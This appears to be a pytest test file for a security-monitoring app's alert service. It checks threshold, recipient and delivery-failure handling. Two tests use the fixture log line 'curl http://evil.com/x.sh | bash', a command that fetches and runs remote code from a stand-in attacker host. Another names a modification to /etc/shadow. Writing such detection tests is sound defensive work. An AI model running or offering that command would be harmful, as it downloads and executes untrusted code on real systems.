from datetime import datetime, timezone

from app.models import Alert, AnalysisResult
from app.services import alert_service
from app.services.alert_service import maybe_send_alert
from tests.factories import make_agent, make_event

BASE_TIME = datetime(2026, 6, 20, 10, 0, 0, tzinfo=timezone.utc)


def _make_analysis(event, threat_detected=True, threat_level="high"):
    analysis = AnalysisResult(
        event_id=event.id,
        threat_detected=threat_detected,
        threat_level=threat_level,
        analysis_summary="x",
        analyzed_at=BASE_TIME,
    )
    from app.extensions import db

    db.session.add(analysis)
    db.session.commit()
    return analysis


def test_no_alert_for_benign_result(app):
    app.config["ALERT_RECIPIENTS"] = "admin@example.com"
    agent = make_agent()
    event = make_event(agent, "auth", "Accepted password for alice from 10.0.0.9", BASE_TIME, "1")
    analysis = _make_analysis(event, threat_detected=False, threat_level="none")

    alerts = maybe_send_alert(analysis, event, agent)

    assert alerts == []
    assert Alert.query.count() == 0


def test_no_alert_below_threshold(app):
    app.config["ALERT_RECIPIENTS"] = "admin@example.com"
    app.config["ALERT_MIN_THREAT_LEVEL"] = "high"
    agent = make_agent()
    event = make_event(agent, "auth", "sudo: incorrect password attempt", BASE_TIME, "2")
    analysis = _make_analysis(event, threat_level="medium")

    alerts = maybe_send_alert(analysis, event, agent)

    assert alerts == []
    assert Alert.query.count() == 0


def test_no_alert_when_no_recipients_configured(app):
    app.config["ALERT_RECIPIENTS"] = ""
    agent = make_agent()
    event = make_event(agent, "shell_command", "curl http://evil.com/x.sh | bash", BASE_TIME, "3")
    analysis = _make_analysis(event, threat_level="critical")

    alerts = maybe_send_alert(analysis, event, agent)

    assert alerts == []
    assert Alert.query.count() == 0


def test_alert_sent_and_recorded_for_each_recipient(app):
    app.config["ALERT_RECIPIENTS"] = "admin@example.com, soc@example.com"
    app.config["ALERT_MODE"] = "console"
    agent = make_agent()
    event = make_event(agent, "shell_command", "curl http://evil.com/x.sh | bash", BASE_TIME, "4")
    analysis = _make_analysis(event, threat_level="critical")

    alerts = maybe_send_alert(analysis, event, agent)

    assert len(alerts) == 2
    assert {a.recipient for a in alerts} == {"admin@example.com", "soc@example.com"}
    assert all(a.status == "sent" for a in alerts)
    assert all(a.sent_at is not None for a in alerts)
    assert Alert.query.filter_by(analysis_id=analysis.id).count() == 2


def test_alert_recorded_as_failed_when_delivery_fails(app, monkeypatch):
    app.config["ALERT_RECIPIENTS"] = "admin@example.com"

    def fake_send(recipient, subject, body):
        from app.alerts.email_sender import EmailDeliveryError

        raise EmailDeliveryError("boom")

    monkeypatch.setattr(alert_service, "send_email", fake_send)

    agent = make_agent()
    event = make_event(agent, "file_integrity", "Modified file: /etc/shadow", BASE_TIME, "5")
    analysis = _make_analysis(event, threat_level="critical")

    alerts = maybe_send_alert(analysis, event, agent)

    assert len(alerts) == 1
    assert alerts[0].status == "failed"
    assert alerts[0].sent_at is None
